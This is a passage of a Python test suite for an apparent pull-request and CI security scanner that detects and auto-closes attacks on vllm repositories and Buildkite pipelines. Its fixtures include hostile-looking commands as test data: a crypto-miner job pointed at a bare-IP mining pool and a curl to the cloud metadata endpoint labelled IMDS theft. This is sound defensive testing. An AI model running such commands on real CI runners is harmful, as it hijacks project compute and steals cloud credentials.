        [JudgeVerdictResult(verdict="benign", reason="false benign", model="claude-opus-5-5")]
    )
    contrib_store = MemoryPRSecurityStore()
    PRSecurityScanner(
        github=gh_contrib,
        buildkite=FakeBuildkite(),
        judge=contrib_judge,
        store=contrib_store,
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert len(contrib_judge.calls) == 1
    assert contrib_store.get_head("vllm-project/vllm", 71503, "contrib1").verdict is PRSecurityVerdict.NEEDS_REVIEW  # type: ignore[union-attr]

    # #9: First-run outage pins initial cursor so recovery after >30 min still retries the held head.
    held_pr = _pr(number=71504, head_sha="held1", updated_at=T0 - timedelta(minutes=10))
    gh_held = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [held_pr]},
        diffs={("vllm-project/vllm", held_pr.base_sha, "held1"): "+x = 1\n"},
    )
    held_store = MemoryPRSecurityStore()
    held_clock = FixedClock(T0)
    held_judge = FakeJudge(
        [
            AnthropicTransientError("outage"),
            JudgeVerdictResult(verdict="benign", reason="ok", model="claude-opus-5-5"),
        ]
    )
    held_scanner = PRSecurityScanner(
        github=gh_held,
        buildkite=FakeBuildkite(),
        judge=held_judge,
        store=held_store,
        outbox=InMemoryOutboxStore(),
        clock=held_clock,
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    )
    held_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    held_clock.current = T0 + timedelta(minutes=45)
    s_rec = held_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=held_clock.current))
    assert s_rec.prs_evaluated == 1
    assert held_store.get_head("vllm-project/vllm", 71504, "held1") is not None

    # #10: Head changes during judge evaluation -> newer honest head is NOT closed.
    race_pr = _pr(number=71505, head_sha="old_bad", changed_files=("vllm/a.py",))
    gh_race = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [race_pr]},
        diffs={("vllm-project/vllm", race_pr.base_sha, "old_bad"): "+x = 1\n"},
    )

    class RacingJudge:
        def judge(self, *, system_prompt: str, user_prompt: str) -> JudgeVerdictResult:
            gh_race.current_head_override[("vllm-project/vllm", 71505)] = ("new_honest", "OPEN")
            return JudgeVerdictResult(verdict="confirmed_attack", reason="old head bad", model="claude-opus-5-5")

    PRSecurityScanner(
        github=gh_race,
        buildkite=FakeBuildkite(),
        judge=RacingJudge(),
        store=MemoryPRSecurityStore(),
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert gh_race.closed_prs == []


def test_codex_round2_regressions() -> None:
    """Covers Codex round-2 findings #1-#11 end-to-end."""
    import json as _json

    # #1: Near-match owner `example-vllm-project` is classified as untrusted fork, not trusted.
    bk_adapter = HttpBuildkiteSecurityAdapter(read_token="tok")

    def fake_near_match(method: str, path: str, **kwargs: object) -> tuple[int, bytes]:
        return (
            200,
            _json.dumps(
                [
                    {
                        "number": 9100,
                        "web_url": "https://buildkite.com/vllm/vime-ci/builds/9100",
                        "state": "running",
                        "commit": "near1",
                        "branch": "evil",
                        "created_at": T0.isoformat(),
                        "pull_request": {
                            "id": "800",
                            "repository": "https://github.com/example-vllm-project/vime.git",
                        },
                        "jobs": [
                            {
                                "type": "script",
                                "id": "j1",
                                "name": "mine",
                                "command": "srbminer --pool stratum+tcp://169.58.15.247:19100",
                                "parallel_group_total": 1,
                            }
                        ],
                    }
                ]
            ).encode(),
        )

    bk_adapter._request = fake_near_match  # type: ignore[method-assign]
    builds = bk_adapter.list_active_builds("vime-ci")
    assert len(builds) == 1
    assert builds[0].is_fork_pr is True
    assert builds[0].creator_trusted is False
    assert (
        evaluate_buildkite_build(builds[0], linked_head=None)[0]
        is BuildkiteSignalSeverity.HARD_EVIDENCE
    )

    # #2: Failed head revalidation (`get_current_pr_head` returns None) does NOT close PR.
    pr_fail_reval = _pr(number=71600, head_sha="h600")
    gh_fail_reval = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [pr_fail_reval]},
        diffs={("vllm-project/vllm", pr_fail_reval.base_sha, "h600"): "+x = 1\n"},
    )
    gh_fail_reval.get_current_pr_head = lambda repo, *, pr_number: None  # type: ignore[method-assign]
    PRSecurityScanner(
        github=gh_fail_reval,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [JudgeVerdictResult(verdict="confirmed_attack", reason="attack", model="claude-opus-5-5")]
        ),
        store=MemoryPRSecurityStore(),
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert gh_fail_reval.closed_prs == []

    # #3: Docs PR mentioning `nohup` goes to Opus 5.5 (never auto-closes without verification).
    doc_pr = _pr(number=71601, head_sha="doc1", changed_files=("docs/guide.md",))
    doc_judge = FakeJudge(
        [JudgeVerdictResult(verdict="benign", reason="Documentation example only.", model="claude-opus-5-5")]
    )
    v_doc, _ = verify_pr_head(
        doc_pr,
        diff_text="+Run the server with nohup python server.py &\n",
        red_flags=("persistence",),
        github=FakeGitHub(),
        judge=doc_judge,
    )
    assert len(doc_judge.calls) == 1
    assert v_doc is PRSecurityVerdict.NEEDS_REVIEW  # Never auto-closed as CONFIRMED_ATTACK

    # #4: Author reopen cancels newly started GHA runs even after earlier successful cancel.
    reopen_pr = _pr(number=71602, head_sha="bad602", changed_files=(".github/workflows/ci.yml",))
    gh_reopen = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [reopen_pr]},
        diffs={("vllm-project/vllm", reopen_pr.base_sha, "bad602"): "+bad\n"},
    )
    reopen_store = MemoryPRSecurityStore()
    reopen_scanner = PRSecurityScanner(
        github=gh_reopen,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [JudgeVerdictResult(verdict="confirmed_attack", reason="bad", model="claude-opus-5-5")]
        ),
        store=reopen_store,
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    )
    reopen_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert len(gh_reopen.cancelled_heads) == 1
    # Author reopens same head -> second poll cancels new GHA runs AND re-closes.
    gh_reopen.prs_by_repo["vllm-project/vllm"] = [
        _pr(
            number=71602,
            head_sha="bad602",
            state="OPEN",
            changed_files=(".github/workflows/ci.yml",),
            updated_at=T0 + timedelta(minutes=2),
        )
    ]
    reopen_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0 + timedelta(minutes=2)))
    assert len(gh_reopen.cancelled_heads) == 2
    assert len(gh_reopen.closed_prs) == 2

    # #5 & #6: Pending enforcement reconciles independently of updated_prs cursor AND posts live Slack alert.
    pending_store = MemoryPRSecurityStore()
    pending_outbox = InMemoryOutboxStore()
    pending_pr = _pr(number=71603, head_sha="shad603", changed_files=(".github/workflows/ci.yml",))
    gh_pend = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [pending_pr]},
        diffs={("vllm-project/vllm", pending_pr.base_sha, "shad603"): "+bad\n"},
    )
    PRSecurityScanner(
        github=gh_pend,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [JudgeVerdictResult(verdict="confirmed_attack", reason="bad", model="claude-opus-5-5")]
        ),
        store=pending_store,
        outbox=pending_outbox,
        clock=FixedClock(T0),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.SHADOW,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    # Advance cursor far beyond overlap window (no updated PRs returned) and flip to LIVE.
    gh_pend.prs_by_repo["vllm-project/vllm"] = []
    gh_pend.current_head_override[("vllm-project/vllm", 71603)] = ("shad603", "OPEN")
    PRSecurityScanner(
        github=gh_pend,
        buildkite=FakeBuildkite(),
        judge=FakeJudge([]),
        store=pending_store,
        outbox=pending_outbox,
        clock=FixedClock(T0 + timedelta(hours=1)),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0 + timedelta(hours=1)))
    assert len(gh_pend.closed_prs) == 1
    assert len(gh_pend.cancelled_heads) == 1
    live_msg = pending_outbox.get_outbox("pr_security:live:attack:vllm-project/vllm:71603:shad603")
    assert live_msg is not None and live_msg.delivery_mode is DeliveryMode.LIVE

    # #7: Maintainer allowlist protects Buildkite even on a brand-new commit SHA.
    allow_store = MemoryPRSecurityStore()
    allow_store.add_allowlist("vllm-project/vime", 801, reopened_by="maint", now=T0)
    bk_allow = FakeBuildkite(
        builds_by_pipeline={
            "vime-ci": [
                BuildkiteBuildSnapshot(
                    pipeline_slug="vime-ci",
                    build_number=9200,
                    web_url="https://buildkite.com/vllm/vime-ci/builds/9200",
                    state="running",
                    commit_sha="brand_new_sha_never_evaluated",
                    branch="pr-801",
                    pull_request_repo="https://github.com/user/vime.git",
                    pull_request_number=801,
                    is_fork_pr=True,
                    creator_trusted=False,
                    created_at=T0,
                    jobs=(BuildkiteJobSnapshot(job_id="j1", name="test", command="pytest", parallelism=40),),
                )
            ]
        }
    )
    PRSecurityScanner(
        github=FakeGitHub(),
        buildkite=bk_allow,
        judge=FakeJudge([]),
        store=allow_store,
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(),
        watched_pipelines=("vime-ci",),
        can_cancel_buildkite=True,
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert bk_allow.cancelled_builds == []

    # #8: Unreadable diff for a contributor on non-CI paths is NEEDS_REVIEW, never SKIP/BENIGN.
    unread_pr = _pr(number=71604, author_association="CONTRIBUTOR", head_sha="unr1", changed_files=("vllm/a.py",))
    unread_store = MemoryPRSecurityStore()
    PRSecurityScanner(
        github=FakeGitHub(
            prs_by_repo={"vllm-project/vllm": [unread_pr]},
            diffs={("vllm-project/vllm", unread_pr.base_sha, "unr1"): None},
        ),
        buildkite=FakeBuildkite(),
        judge=FakeJudge([]),
        store=unread_store,
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    saved_unread = unread_store.get_head("vllm-project/vllm", 71604, "unr1")
    assert saved_unread is not None
    assert saved_unread.verdict is PRSecurityVerdict.NEEDS_REVIEW

    # #11: Buildkite adapter paginates past 5 pages (251+ active builds).
    paged_adapter = HttpBuildkiteSecurityAdapter(read_token="tok")

    def fake_6_pages(method: str, path: str, **kwargs: object) -> tuple[int, bytes]:
        page_num = int(path.split("page=")[-1])
        count = 50 if page_num <= 5 else 1
        items = [
            {
                "number": (page_num - 1) * 50 + idx + 1,
                "web_url": "https://buildkite.com/vllm/ci/builds/1",
                "state": "running",
                "commit": f"sha{page_num}_{idx}",
                "branch": "main",
                "created_at": T0.isoformat(),
                "jobs": [],
            }
            for idx in range(count)
        ]
        return 200, _json.dumps(items).encode()

    paged_adapter._request = fake_6_pages  # type: ignore[method-assign]
    assert len(paged_adapter.list_active_builds("ci")) == 251


def test_codex_round3_regressions() -> None:
    """Covers Codex round-3 findings #1-#5 end-to-end (#6 is in test_anthropic.py)."""
    import json as _json

    # #1: Completed Buildkite job from 7h ago does NOT get a 420-min elapsed timeout.
    bk_adapter = HttpBuildkiteSecurityAdapter(read_token="tok")

    def fake_completed_job(method: str, path: str, **kwargs: object) -> tuple[int, bytes]:
        old_start = (datetime.now(timezone.utc) - timedelta(hours=7)).isoformat()
        old_finish = (datetime.now(timezone.utc) - timedelta(hours=6, minutes=59)).isoformat()
        return (
            200,
            _json.dumps(
                [
                    {
                        "number": 9300,
                        "web_url": "https://buildkite.com/vllm/vime-ci/builds/9300",
                        "state": "running",
                        "commit": "oksha",
                        "branch": "fork-pr",
                        "created_at": old_start,
                        "pull_request": {
                            "id": "810",
                            "repository": "https://github.com/user/vime.git",
                        },
                        "jobs": [
                            {
                                "type": "script",
                                "id": "j1",
                                "name": "done",
                                "state": "passed",
                                "command": "pytest",
                                "started_at": old_start,
                                "finished_at": old_finish,
                            }
                        ],
                    }
                ]
            ).encode(),
        )

    bk_adapter._request = fake_completed_job  # type: ignore[method-assign]
    builds = bk_adapter.list_active_builds("vime-ci")
    assert builds[0].jobs[0].timeout_in_minutes is None
    assert evaluate_buildkite_build(builds[0], linked_head=None)[0] is BuildkiteSignalSeverity.NONE

    # #2: Circuit breaker stops serial Anthropic calls after first outage so Buildkite still scans.
    pr_a = _pr(number=71701, head_sha="a701")
    pr_b = _pr(number=71702, head_sha="b702")
    gh_out = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [pr_a, pr_b]},
        diffs={
            ("vllm-project/vllm", pr_a.base_sha, "a701"): "+x = 1\n",
            ("vllm-project/vllm", pr_b.base_sha, "b702"): "+y = 2\n",
        },
    )
    outage_judge = FakeJudge([AnthropicTransientError("timeout"), AnthropicTransientError("timeout")])
    outage_store = MemoryPRSecurityStore()
    outage_bk = FakeBuildkite(builds_by_pipeline={"ci": []})
    s_out = PRSecurityScanner(
        github=gh_out,
        buildkite=outage_bk,
        judge=outage_judge,
        store=outage_store,
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=("ci",),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert len(outage_judge.calls) == 1  # Circuit breaker prevented second call
    assert s_out.prs_held_on_outage == 2
    assert outage_store.get_cursor("github:vllm-project/vllm") is not None

    # #3: Failed permission lookup (HTTP 503 -> None) defers re-closing a reopened PR.
    gh_perm = HttpGitHubSecurityAdapter(token="tok")
    gh_perm._request = lambda method, url, **kw: (503, b"unavailable")  # type: ignore[method-assign]
    assert gh_perm._resolve_actor_association("vllm-project/vllm", "maint") is None

    reopen_unknown = _pr(
        number=71703,
        head_sha="bad703",
        state="OPEN",
        reopened_by="maint",
        reopened_by_association=None,
    )
    gh_defer = FakeGitHub(prs_by_repo={"vllm-project/vllm": [reopen_unknown]})
    defer_store = MemoryPRSecurityStore()
    defer_store.save_head(
        PRHeadRecord(
            repo="vllm-project/vllm",
            pr_number=71703,
            head_sha="bad703",
            base_sha=reopen_unknown.base_sha,
            author="ext",
            author_association="NONE",
            risk_gate=RiskGateDecision.SCAN,
            verdict=PRSecurityVerdict.CONFIRMED_ATTACK,
            reason="bad",
            closed_pr=True,
        ),
        now=T0,
    )
    PRSecurityScanner(
        github=gh_defer,
        buildkite=FakeBuildkite(),
        judge=FakeJudge([]),
        store=defer_store,
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert gh_defer.closed_prs == []

    # #4 & #5: Shadow -> Live promotes ALERT_ONLY confirmed attacks, NEEDS_REVIEW,
    # and updates alert_delivery_id to the live ID so thread linkage works.
    ro_pr = _pr(repo="vllm-project/vime", number=820, head_sha="ro820")
    rev_pr = _pr(repo="vllm-project/vllm", number=71704, head_sha="rev704")
    gh_promo = FakeGitHub(
        prs_by_repo={
            "vllm-project/vime": [ro_pr],
            "vllm-project/vllm": [rev_pr],
        },
        diffs={
            ("vllm-project/vime", ro_pr.base_sha, "ro820"): "+bad\n",
            ("vllm-project/vllm", rev_pr.base_sha, "rev704"): "+ambig\n",
        },
    )
    promo_store = MemoryPRSecurityStore()
    promo_outbox = InMemoryOutboxStore()
    PRSecurityScanner(
        github=gh_promo,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [
                JudgeVerdictResult(verdict="confirmed_attack", reason="miner", model="claude-opus-5-5"),
                JudgeVerdictResult(verdict="needs_review", reason="check", model="claude-opus-5-5"),
            ]
        ),
        store=promo_store,
        outbox=promo_outbox,
        clock=FixedClock(T0),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.SHADOW,
        watched_repos=(
            WatchedRepo("vllm-project/vime", RepoCapability.ALERT_ONLY),
            WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),
        ),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))

    PRSecurityScanner(
        github=gh_promo,
        buildkite=FakeBuildkite(),
        judge=FakeJudge([]),
        store=promo_store,
        outbox=promo_outbox,
        clock=FixedClock(T0 + timedelta(minutes=2)),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(
            WatchedRepo("vllm-project/vime", RepoCapability.ALERT_ONLY),
            WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),
        ),
        watched_pipelines=(),
    ).handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0 + timedelta(minutes=2)))

    live_ro = promo_outbox.get_outbox("pr_security:live:attack:vllm-project/vime:820:ro820")
    live_rev = promo_outbox.get_outbox("pr_security:live:review:vllm-project/vllm:71704:rev704")
    assert live_ro is not None and live_ro.delivery_mode is DeliveryMode.LIVE
    assert live_rev is not None and live_rev.delivery_mode is DeliveryMode.LIVE
    assert promo_store.get_head("vllm-project/vime", 820, "ro820").alert_delivery_id == "pr_security:live:attack:vllm-project/vime:820:ro820"  # type: ignore[union-attr]
    assert promo_store.get_head("vllm-project/vllm", 71704, "rev704").alert_delivery_id == "pr_security:live:review:vllm-project/vllm:71704:rev704"  # type: ignore[union-attr]


def test_postgres_pr_security_store_reuses_single_connection_and_closes_cleanly() -> None:
    class FakeCursor:
        def __enter__(self) -> "FakeCursor":
            return self

        def __exit__(self, *args: object) -> None:
            pass

        def execute(self, sql: str, params: object = None) -> None:
            pass

        def fetchone(self) -> None:
            return None

    class FakeConn:
        def __init__(self) -> None:
            self.closed = False

        def transaction(self) -> "FakeConn":
            return self

        def __enter__(self) -> "FakeConn":
            return self

        def __exit__(self, *args: object) -> None:
            pass

        def cursor(self) -> FakeCursor:
            return FakeCursor()

        def close(self) -> None:
            self.closed = True

    connections: list[FakeConn] = []

    def fake_connect(url: str) -> FakeConn:
        conn = FakeConn()
        connections.append(conn)
        return conn

    store = PostgresPRSecurityStore(database_url="postgresql://test", connect=fake_connect)
    store.get_cursor("github:vllm-project/vllm")
    store.is_allowlisted("vllm-project/vllm", 71000)
    store.get_head("vllm-project/vllm", 71000, "sha1")
    store.get_buildkite_signal("ci", 100)
    assert len(connections) == 1
    assert not connections[0].closed

    store.close()
    assert connections[0].closed
    # Calling again after close transparently opens a fresh connection.
    store.get_cursor("github:vllm-project/vllm")
    assert len(connections) == 2
    store.close()


def test_full_reopen_lifecycle_author_reclose_honest_push_and_maintainer_allowlist() -> None:
    clock = FixedClock(T0)
    store = MemoryPRSecurityStore()
    outbox = InMemoryOutboxStore()

    # 1. Initial attack head -> auto-closed, Slack alert sent.
    pr1 = _pr(number=71200, head_sha="bad1", updated_at=T0)
    gh = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [pr1]},
        diffs={("vllm-project/vllm", pr1.base_sha, "bad1"): "+curl http://169.254.169.254/latest\n"},
    )
    scanner = PRSecurityScanner(
        github=gh,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [
                JudgeVerdictResult(verdict="confirmed_attack", reason="IMDS theft.", model="claude-opus-5-5"),
                JudgeVerdictResult(verdict="benign", reason="Clean fix.", model="claude-opus-5-5"),
            ]
        ),
        store=store,
        outbox=outbox,
        clock=clock,
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    )
    scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert len(gh.closed_prs) == 1
    store.slack_ts_by_delivery["pr_security:live:attack:vllm-project/vllm:71200:bad1"] = "1700000001.000100"

    # 2. Author reopens same head -> re-closed with threaded Slack update.
    t1 = T0 + timedelta(minutes=2)
    clock.current = t1
    pr2 = _pr(number=71200, head_sha="bad1", state="OPEN", updated_at=t1, reopened_by="newuser", reopened_by_association="FIRST_TIME_CONTRIBUTOR")
    gh.prs_by_repo["vllm-project/vllm"] = [pr2]
    scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=t1))
    assert len(gh.closed_prs) == 2
    reclose_msg = outbox.get_outbox(
        f"pr_security:live:reclose:vllm-project/vllm:71200:bad1:{int(t1.timestamp())}"
    )
    assert reclose_msg is not None
    assert reclose_msg.payload.get("thread_ts") == "1700000001.000100"

    # 3. Author pushes a new honest head -> evaluated on its own diff (no sticky mark!).
    t2 = T0 + timedelta(minutes=4)
    clock.current = t2
    pr3 = _pr(number=71200, head_sha="good2", state="OPEN", updated_at=t2)
    gh.prs_by_repo["vllm-project/vllm"] = [pr3]
    gh.diffs[("vllm-project/vllm", pr3.base_sha, "good2")] = "+x = 1\n"
    scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=t2))
    assert len(gh.closed_prs) == 2  # NOT closed again
    saved_good = store.get_head("vllm-project/vllm", 71200, "good2")
    assert saved_good is not None and saved_good.verdict is PRSecurityVerdict.BENIGN

    # 4. Maintainer reopens PR -> allowlisted + threaded Slack update; future pushes skipped.
    t3 = T0 + timedelta(minutes=6)
    clock.current = t3
    pr4 = _pr(
        number=71200,
        head_sha="good2",
        state="OPEN",
        updated_at=t3,
        reopened_by="maintainer1",
        reopened_by_association="MEMBER",
    )
    gh.prs_by_repo["vllm-project/vllm"] = [pr4]
    s4 = scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=t3))
    assert s4.allowlisted_reopens == 1
    assert store.is_allowlisted("vllm-project/vllm", 71200)
    allow_msg = outbox.get_outbox("pr_security:allowlist:vllm-project/vllm:71200:good2")
    assert allow_msg is not None
    assert allow_msg.payload.get("thread_ts") == "1700000001.000100"


# ---------------------------------------------------------------------------
# Buildkite Abuse Detection & Strict Cancellation Bar
# ---------------------------------------------------------------------------


def test_buildkite_cancels_only_on_hard_evidence_and_routes_soft_anomalies_quietly() -> None:
    fork_miner = BuildkiteBuildSnapshot(
        pipeline_slug="vime-ci",
        build_number=2112,
        web_url="https://buildkite.com/vllm/vime-ci/builds/2112",
        state="running",
        commit_sha="cccc3333",
        branch="attack-branch",
        pull_request_repo="https://github.com/attacker/vime.git",
        pull_request_number=593,
        is_fork_pr=True,
        creator_trusted=False,
        created_at=T0,
        jobs=(BuildkiteJobSnapshot(job_id="j1", name="mine", command="echo ok", parallelism=40),),
    )
    member_pipeline_edit = BuildkiteBuildSnapshot(
        pipeline_slug="llm-compressor",
        build_number=2819,
        web_url="https://buildkite.com/vllm/llm-compressor/builds/2819",
        state="running",
        commit_sha="dddd4444",
        branch="recon-branch",
        pull_request_repo=None,
        pull_request_number=3585,
        is_fork_pr=False,
        creator_trusted=True,
        created_at=T0,
        modifies_pipeline_yaml=True,
    )
    normal_build = BuildkiteBuildSnapshot(
        pipeline_slug="ci",
        build_number=107000,
        web_url="https://buildkite.com/vllm/ci/builds/107000",
        state="running",
        commit_sha="eeee5555",
        branch="main",
        pull_request_repo=None,
        pull_request_number=None,
        is_fork_pr=False,
        creator_trusted=True,
        created_at=T0,
    )

    assert evaluate_buildkite_build(fork_miner, linked_head=None)[0] is BuildkiteSignalSeverity.HARD_EVIDENCE
    assert evaluate_buildkite_build(member_pipeline_edit, linked_head=None)[0] is BuildkiteSignalSeverity.SOFT_ANOMALY
    assert evaluate_buildkite_build(normal_build, linked_head=None)[0] is BuildkiteSignalSeverity.NONE

    bk = FakeBuildkite(
        builds_by_pipeline={
            "vime-ci": [fork_miner],
            "llm-compressor": [member_pipeline_edit],
            "ci": [normal_build],
        }
    )
    outbox = InMemoryOutboxStore()
    scanner = PRSecurityScanner(
        github=FakeGitHub(),
        buildkite=bk,
        judge=FakeJudge([]),
        store=MemoryPRSecurityStore(),
        outbox=outbox,
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(),
        watched_pipelines=("vime-ci", "llm-compressor", "ci"),
        can_cancel_buildkite=True,
    )

    summary = scanner.handle_command(
        ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0)
    )

    assert summary.builds_cancelled == 1
    assert summary.builds_soft_anomalies == 1
    assert bk.cancelled_builds == [("vime-ci", 2112)]  # NEVER cancels member_pipeline_edit!
    attack_msg = outbox.get_outbox("pr_security:live:bk_attack:vime-ci:2112")
    soft_msg = outbox.get_outbox("pr_security:bk_review:llm-compressor:2819")
    assert attack_msg is not None and attack_msg.destination == "C_CI_ALERT"
    assert "🚨" in attack_msg.payload["blocks"][0]["text"]["text"]
    assert soft_msg is not None and soft_msg.destination == "D_QUIET_REVIEW"
    assert "⚠️" in soft_msg.payload["blocks"][0]["text"]["text"]


def test_env_parsers_handle_defaults_and_custom_lists() -> None:
    assert parse_watched_repos_env(None) == DEFAULT_WATCHED_REPOS
    parsed = parse_watched_repos_env("vllm-project/vllm:enforce, vllm-project/vime")
    assert parsed == (
        WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),
        WatchedRepo("vllm-project/vime", RepoCapability.ALERT_ONLY),
    )
    assert parse_watched_pipelines_env("ci, vime-ci") == ("ci", "vime-ci")


# ---------------------------------------------------------------------------
# Replay against real saved attack & false-alarm diffs (when present locally)
# ---------------------------------------------------------------------------


_SAVED_DIFFS_DIR = Path.home() / "Documents" / "fleet-tools" / "tests" / "cases" / "workflow-prs" / "diffs"


@pytest.mark.skipif(not _SAVED_DIFFS_DIR.is_dir(), reason="local saved replay diffs not present")
def test_replay_saved_real_attacks_and_false_alarms() -> None:
    # Real attack vllm#69944 (SRBMiner + bare IP + persistence + docker.sock) must hit hard red flags.
    attack_69944 = (_SAVED_DIFFS_DIR / "vllm-69944.diff").read_text(errors="replace")
    flags_69944 = set(scan_red_flags(attack_69944))
    assert {"mining", "persistence", "public_bare_ip", "runner_secrets"} <= flags_69944

    # Saved historical false alarms must trigger ZERO hard red flags.
    for filename in (
        "vllm-51312.diff",
        "vllm-54355.diff",
        "vllm-67826.diff",
        "vllm-69544.diff",
        "vllm-69546.diff",
        "vllm-70077.diff",
    ):
        diff_text = (_SAVED_DIFFS_DIR / filename).read_text(errors="replace")
        assert scan_red_flags(diff_text) == (), f"unexpected red flag on {filename}"

    # Empty diff vllm#67826 resolves immediately to BENIGN without calling Opus 5.5.
    empty_67826 = (_SAVED_DIFFS_DIR / "vllm-67826.diff").read_text(errors="replace")
    judge = FakeJudge([])
    verdict, _ = verify_pr_head(
        _pr(number=67826), diff_text=empty_67826, red_flags=(), github=FakeGitHub(), judge=judge
    )
    assert verdict is PRSecurityVerdict.BENIGN
    assert not judge.calls


@pytest.mark.parametrize(
    ("status", "body"),
    [
        (429, b"rate limit exceeded"),
        (500, b"internal server error"),
        (502, b"bad gateway"),
        (503, b"service unavailable"),
        (504, b"gateway timeout"),
        (403, b'{"message": "API rate limit exceeded"}'),
        (403, b'{"message": "You have exceeded a secondary rate limit"}'),
        (403, b"Please do not try scraping GitHub"),
    ],
)
def test_http_github_read_compare_diff_raises_transient_on_retryable_http(
    monkeypatch: pytest.MonkeyPatch, status: int, body: bytes
) -> None:
    adapter = HttpGitHubSecurityAdapter(token="test-token")
